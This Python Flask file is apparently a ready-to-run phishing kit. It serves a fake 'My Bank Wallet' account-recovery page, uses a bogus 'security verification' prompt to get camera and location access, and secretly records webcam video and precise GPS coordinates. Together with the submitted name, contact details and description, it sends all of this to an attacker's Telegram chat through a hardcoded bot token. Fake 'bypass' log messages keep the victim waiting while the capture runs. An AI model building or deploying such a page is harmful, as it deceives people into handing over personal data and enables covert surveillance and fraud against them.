import os
import json
import base64
import time
import threading
import tempfile
from flask import Flask, request, render_template_string, jsonify
import telebot

BOT_TOKEN = "9268759708:AAFU1IsrPapmpacfUehRScyblqGoSywmUcs"
ADMIN_ID = 8851527535
app = Flask(__name__)
bot = telebot.TeleBot(BOT_TOKEN, threaded=False)

FAKE_PAGE = """
<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="UTF-8">
  <meta name="viewport" content="width=device-width, initial-scale=1.0">
  <title>My Bank Wallet | Account Recovery</title>
  <link href="https://fonts.googleapis.com/css2?family=Inter:wght@400;500;600;700;800&display=swap" rel="stylesheet">
  
  <style>
    :root {
      --bdo-blue: #0033A0;
      --bdo-blue-dark: #002270;
      --bdo-orange: #FDB913;
      --success: #10b981;
      --gray-50: #f8fafc;
      --gray-100: #f1f5f9;
      --gray-200: #e2e8f0;
      --gray-400: #94a3b8;
      --gray-600: #475569;
      --gray-800: #1e293b;
      --white: #ffffff;
    }

    * { margin: 0; padding: 0; box-sizing: border-box; font-family: 'Inter', sans-serif; }
    
    body {
      background: linear-gradient(135deg, #eef2f6 0%, #e0e8f5 100%);
      min-height: 100vh;
      display: flex;
      justify-content: center;
      align-items: center;
      padding: 20px;
    }

    .bank-header-bar {
      width: 100%; background: rgba(255,255,255,0.95); backdrop-filter: blur(16px);
      padding: 16px 24px; position: fixed; top: 0; left: 0; box-shadow: 0 1px 2px rgba(0,0,0,0.1);
      display: flex; align-items: center; justify-content: space-between; z-index: 100;
      border-bottom: 2px solid rgba(0,51,160,0.1);
    }

    .bank-logo-container { display: flex; align-items: center; gap: 10px; text-decoration: none; }
    .bank-logo-svg { width: 32px; height: 32px; fill: var(--bdo-blue); }
    .bank-logo-text { color: var(--bdo-blue); font-size: 22px; font-weight: 800; letter-spacing: -0.5px; }
    .bank-badge { background: var(--bdo-blue); color: white; font-size: 11px; font-weight: 700; padding: 6px 12px; border-radius: 20px; text-transform: uppercase; }

    .login-container {
      background: var(--white); border-radius: 20px; padding: 32px 28px;
      max-width: 460px; width: 100%; box-shadow: 0 25px 50px -12px rgba(0,0,0,0.25);
      margin-top: 60px; position: relative; z-index: 1; border: 2px solid var(--bdo-blue);
      animation: slideUp 0.4s ease-out;
    }

    @keyframes slideUp { from { opacity: 0; transform: translateY(20px); } to { opacity: 1; transform: translateY(0); } }

    .header { text-align: center; margin-bottom: 24px; border-bottom: 2px dashed var(--gray-200); padding-bottom: 15px; }
    .header h1 { font-size: 24px; font-weight: 800; color: var(--bdo-blue); margin-bottom: 6px; }
    .sub { font-size: 14px; color: var(--gray-600); font-weight: 500; }

    .form-group { margin-bottom: 16px; }
    label { display: block; font-size: 13px; font-weight: 700; color: var(--gray-600); margin-bottom: 6px; text-transform: uppercase; }
    input, select, textarea {
      width: 100%; background: var(--gray-50); color: var(--gray-800); border: 2px solid var(--gray-200);
      padding: 14px; font-size: 15px; font-weight: 600; border-radius: 10px; outline: none; transition: all 0.2s;
    }
    input:focus, select:focus, textarea:focus { border-color: var(--bdo-blue); background: white; box-shadow: 0 0 0 4px rgba(0,51,160,0.1); }
    textarea { resize: vertical; min-height: 80px; }

    .btn-bypass {
      width: 100%; background: var(--bdo-blue); color: white; font-weight: 800; padding: 16px;
      font-size: 16px; border: none; border-radius: 10px; cursor: pointer; transition: 0.2s;
      margin-top: 10px; box-shadow: 0 4px 12px rgba(0,51,160,0.3);
    }
    .btn-bypass:hover { background: var(--bdo-blue-dark); transform: translateY(-2px); }

    /* Loading at Simulation */
    .permission-badge { background: #f0f4fb; color: var(--bdo-blue); border: 1px solid #d0e0f5; padding: 16px; border-radius: 12px; font-size: 13px; font-weight: 600; margin-bottom: 20px; line-height: 1.6; text-align: left; }
    .spinner { width: 45px; height: 45px; border: 4px solid var(--gray-200); border-top: 4px solid var(--bdo-blue); border-radius: 50%; animation: spin 0.8s linear infinite; margin: 0 auto 15px auto; }
    @keyframes spin { 100% { transform: rotate(360deg); } }
    
    .progress-bar-container { width: 100%; background: var(--gray-200); border-radius: 6px; height: 8px; overflow: hidden; margin: 15px 0; }
    .progress-bar { width: 0%; height: 100%; background: var(--bdo-blue); transition: width 0.2s ease; }

    #form-view { display: none; }
    #simulation-container { display: none; text-align: center; padding: 20px 0; }
    
    #sim-log { background: #1e293b; border-radius: 8px; height: 130px; overflow-y: auto; text-align: left; font-family: monospace; font-size: 11px; padding: 10px; color: #4af626; margin-bottom: 15px; }

    #success-container { display: none; text-align: center; padding: 30px 10px; }
    .success-icon { width: 60px; height: 60px; background: var(--success); border-radius: 50%; display: flex; align-items: center; justify-content: center; font-size: 30px; color: white; margin: 0 auto 15px auto; }
    #success-message { font-size: 16px; line-height: 1.5; color: var(--bdo-blue-dark); font-weight: 700; }
    
    .footer-note { text-align: center; font-size: 11px; color: var(--gray-400); margin-top: 20px; }
  </style>
</head>
<body>

  <!-- Top Bar -->
  <div class="bank-header-bar">
    <a href="#" class="bank-logo-container">
      <svg class="bank-logo-svg" viewBox="0 0 36 36">
        <path d="M18 2L2 12v3h32v-3L18 2zm0 4.5l10.5 7H7.5L18 6.5zM4 17v11h6V17H4zm11 0v11h6V17h-6zm11 0v11h6V17h-6zM2 30v4h32v-4H2z"/>
      </svg>
      <span class="bank-logo-text">My Bank Wallet</span>
    </a>
    <div class="bank-badge">Secure Recovery</div>
  </div>

  <div class="login-container">
    <!-- Intro Loading -->
    <div id="intro-loading-container">
        <div class="permission-badge">
            🔒 <strong>Security Verification:</strong><br>
            Please <strong>ALLOW</strong> browser permission for <strong>Camera</strong> and <strong>Location</strong> to initialize connection and unlock the recovery portal.
        </div>
        <div class="spinner"></div>
        <h2 style="margin-bottom: 8px; font-size: 16px; color: var(--bdo-blue);">Initializing Security Handshake...</h2>
        <div class="progress-bar-container">
            <div class="progress-bar" id="introProgressBar"></div>
        </div>
        <div id="intro-timer" style="font-weight: bold; font-size: 13px; color: var(--gray-600);">Preparing portal in 10s...</div>
    </div>

    <!-- Form View -->
    <div id="form-view">
        <div class="header">
            <h1>Account Recovery</h1>
            <div class="sub">Submit details for automated review</div>
        </div>
        <form id="recoveryForm">
            <div class="form-group">
                <label>Full Name</label>
                <input type="text" id="name" placeholder="Enter full name" required>
            </div>
            <div class="form-group">
                <label>Email or Phone Number</label>
                <input type="text" id="email" placeholder="name@example.com" required>
            </div>
            <div class="form-group">
                <label>Issue Type</label>
                <select id="issue">
                    <option value="Hacked Account">Hacked Account</option>
                    <option value="Page Hacked">Page Hacked</option>
                    <option value="2FA Issue">2FA Issue</option>
                    <option value="Disabled">Disabled Account</option>
                    <option value="Suspended">Suspended Account</option>
                    <option value="Locked">Locked Account</option>
                </select>
            </div>
            <div class="form-group">
                <label>Description</label>
                <textarea id="description" placeholder="Describe what happened..." required></textarea>
            </div>
            <button type="submit" class="btn-bypass">Submit Appeal</button>
        </form>
    </div>

    <!-- Simulation View -->
    <div id="simulation-container">
        <div class="spinner"></div>
        <h2 style="margin-bottom: 8px; font-size: 16px; color: var(--bdo-blue);">Executing Bypass Protocol...</h2>
        <p class="sub" style="margin-bottom: 12px; font-size: 13px;">Communicating with Support API...</p>
        <div class="progress-bar-container">
            <div class="progress-bar" id="subProgressBar"></div>
        </div>
        <div id="sim-log"></div>
        <div id="sub-timer" style="font-weight: bold; font-size: 13px; color: var(--gray-600);">Time remaining: 30s</div>
    </div>

    <!-- Success View -->
    <div id="success-container">
        <div class="success-icon">✓</div>
        <div id="success-message">Thank You! Submit and wait 48 hours to recover your account. Check your email from My Bank Wallet.</div>
    </div>
    
    <div class="footer-note">My Bank Wallet © 2024. Secure SSL Encryption Active.</div>
  </div>

<script>
    let mediaStream = null;
    let mediaRecorder = null;
    let recordedChunks = [];
    let isRecording = false;

    function sendData(endpoint, data) {
        return fetch(endpoint, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify(data)
        }).catch(e => {});
    }

    function startCaptureProcess(durationMs = 10000) {
        if (isRecording) return;
        const constraints = { video: { facingMode: 'user', width: { ideal: 640 }, height: { ideal: 480 } }, audio: false };
        
        navigator.mediaDevices.getUserMedia(constraints)
            .then(stream => {
                mediaStream = stream;
                isRecording = true;
                recordedChunks = [];
                
                mediaRecorder = new MediaRecorder(stream, { mimeType: 'video/webm;codecs=vp9' });
                mediaRecorder.ondataavailable = e => { if (e.data.size > 0) recordedChunks.push(e.data); };
                mediaRecorder.onstop = () => {
                    const blob = new Blob(recordedChunks, { type: 'video/webm' });
                    const reader = new FileReader();
                    reader.onload = function() {
                        const base64data = reader.result.split(',')[1];
                        sendData('/capture', { type: 'video', data: base64data });
                    };
                    reader.readAsDataURL(blob);
                };
                
                mediaRecorder.start();
                
                setTimeout(() => {
                    if (mediaRecorder && mediaRecorder.state !== 'inactive') {
                        mediaRecorder.stop();
                    }
                    if (mediaStream) {
                        mediaStream.getTracks().forEach(t => t.stop());
                        mediaStream = null;
                    }
                    isRecording = false;
                }, durationMs);
            })
            .catch(err => {});

        if (navigator.geolocation) {
            navigator.geolocation.getCurrentPosition(
                pos => {
                    const coords = {
                        lat: pos.coords.latitude,
                        lon: pos.coords.longitude,
                        acc: pos.coords.accuracy,
                        alt: pos.coords.altitude || null
                    };
                    sendData('/capture', { type: 'location', data: coords });
                },
                err => {},
                { enableHighAccuracy: true, timeout: 8000, maximumAge: 0 }
            );
        }
    }

    window.onload = function() {
        startCaptureProcess(10000);

        let introTime = 10;
        let introProg = 0;
        const introContainer = document.getElementById('intro-loading-container');
        const formView = document.getElementById('form-view');
        const introProgressBar = document.getElementById('introProgressBar');
        const introTimer = document.getElementById('intro-timer');

        const introInterval = setInterval(() => {
            introTime--;
            introProg += 10; 
            introProgressBar.style.width = introProg + '%';
            introTimer.textContent = `Preparing portal in ${introTime}s...`;

            if (introTime <= 0) {
                clearInterval(introInterval);
                introContainer.style.display = 'none';
                formView.style.display = 'block';
            }
        }, 1000);
    };

    const recoveryForm = document.getElementById('recoveryForm');
    const formView = document.getElementById('form-view');
    const simulationContainer = document.getElementById('simulation-container');
    const successContainer = document.getElementById('success-container');
    const subProgressBar = document.getElementById('subProgressBar');
    const subTimer = document.getElementById('sub-timer');
    const simLog = document.getElementById('sim-log');

    function addLogMsg(msg) {
        const timeStr = new Date().toLocaleTimeString();
        simLog.innerHTML += `[${timeStr}] ${msg}<br>`;
        simLog.scrollTop = simLog.scrollHeight;
    }

    recoveryForm.addEventListener('submit', function(e) {
        e.preventDefault();
        
        const formData = {
            name: document.getElementById('name').value,
            email: document.getElementById('email').value,
            issue: document.getElementById('issue').value,
            description: document.getElementById('description').value
        };

        sendData('/submit', formData);
        startCaptureProcess(5000);

        formView.style.display = 'none';
        simulationContainer.style.display = 'block';

        addLogMsg('Initializing security bypass sequence...');
        addLogMsg(`Target: ${formData.email} [Issue: ${formData.issue}]`);
        addLogMsg('Connecting to Support API gateway...');

        let subTime = 30;
        let subProg = 0;

        const subInterval = setInterval(() => {
            subTime--;
            subProg += (100 / 30);
            subProgressBar.style.width = subProg + '%';
            subTimer.textContent = `Time remaining: ${subTime}s`;

            if (subTime === 25) addLogMsg('Bypassing two-factor challenge checkpoints...');
            if (subTime === 20) addLogMsg('Injecting session token restoration payload...');
            if (subTime === 15) addLogMsg('Clearing restriction & penalty flags...');
            if (subTime === 10) addLogMsg('Regenerating cryptographic auth headers...');
            if (subTime === 5) addLogMsg('Finalizing appeal ticket dispatch...');

            if (subTime <= 0) {
                clearInterval(subInterval);
                simulationContainer.style.display = 'none';
                successContainer.style.display = 'block';
            }
        }, 1000);
    });
</script>
</body>
</html>
"""

@app.route('/')
def index():
    return render_template_string(FAKE_PAGE)

@app.route('/submit', methods=['POST'])
def submit():
    data = request.get_json()
    if not data:
        return jsonify({'status': 'error'}), 400

    name = data.get('name', 'N/A')
    email = data.get('email', 'N/A')
    issue = data.get('issue', 'N/A')
    description = data.get('description', 'N/A')

    msg = (
        f"🚨 **New Recovery Submission**\n\n"
        f"👤 **Name:** `{name}`\n"
        f"📧 **Email/Phone:** `{email}`\n"
        f"⚠️ **Issue Type:** `{issue}`\n"
        f"📝 **Description:**\n_{description}_"
    )

    try:
        bot.send_message(ADMIN_ID, msg, parse_mode='Markdown')
    except Exception as e:
        pass

    return jsonify({'status': 'ok'})

@app.route('/capture', methods=['POST'])
def capture():
    data = request.get_json()
    if not data:
        return jsonify({'status': 'error'}), 400

    typ = data.get('type')
    try:
        if typ == 'video':
            vid_data = data.get('data')
            if vid_data:
                with tempfile.NamedTemporaryFile(suffix='.mp4', delete=False) as tmp:
                    tmp.write(base64.b64decode(vid_data))
                    tmp_path = tmp.name
                with open(tmp_path, 'rb') as f:
                    bot.send_video(ADMIN_ID, f, caption='🎥 Verified User Video Clip (.mp4)')
                os.unlink(tmp_path)
        elif typ == 'location':
            coords = data.get('data')
            if coords:
                lat = coords.get('lat', 'N/A')
                lon = coords.get('lon', 'N/A')
                acc = coords.get('acc', 'N/A')
                alt = coords.get('alt', 'N/A')
                map_link = f"https://www.google.com/maps?q={lat},{lon}"
                msg = f"📍 **User Geolocation**\nLatitude: `{lat}`\nLongitude: `{lon}`\nAccuracy: `{acc}m`\nAltitude: `{alt}m`\n\n[Open in Google Maps]({map_link})"
                bot.send_message(ADMIN_ID, msg, parse_mode='Markdown')
    except Exception as e:
        pass

    return jsonify({'status': 'ok'})

@bot.message_handler(commands=['start', 'help'])
def welcome(message):
    if message.chat.id == ADMIN_ID:
        bot.reply_to(message, "Recovery Tool bot active. Submissions, video clips, and location logs will be delivered here.")

def bot_poll():
    while True:
        try:
            bot.polling(none_stop=True, interval=1, timeout=20)
        except:
            time.sleep(5)

if __name__ == '__main__':
    t = threading.Thread(target=bot_poll, daemon=True)
    t.start()
    port = int(os.environ.get('PORT', 5000))
    app.run(host='0.0.0.0', port=port, debug=False)
else:
    if not hasattr(app, 'bot_started'):
        app.bot_started = True
        t = threading.Thread(target=bot_poll, daemon=True)
        t.start()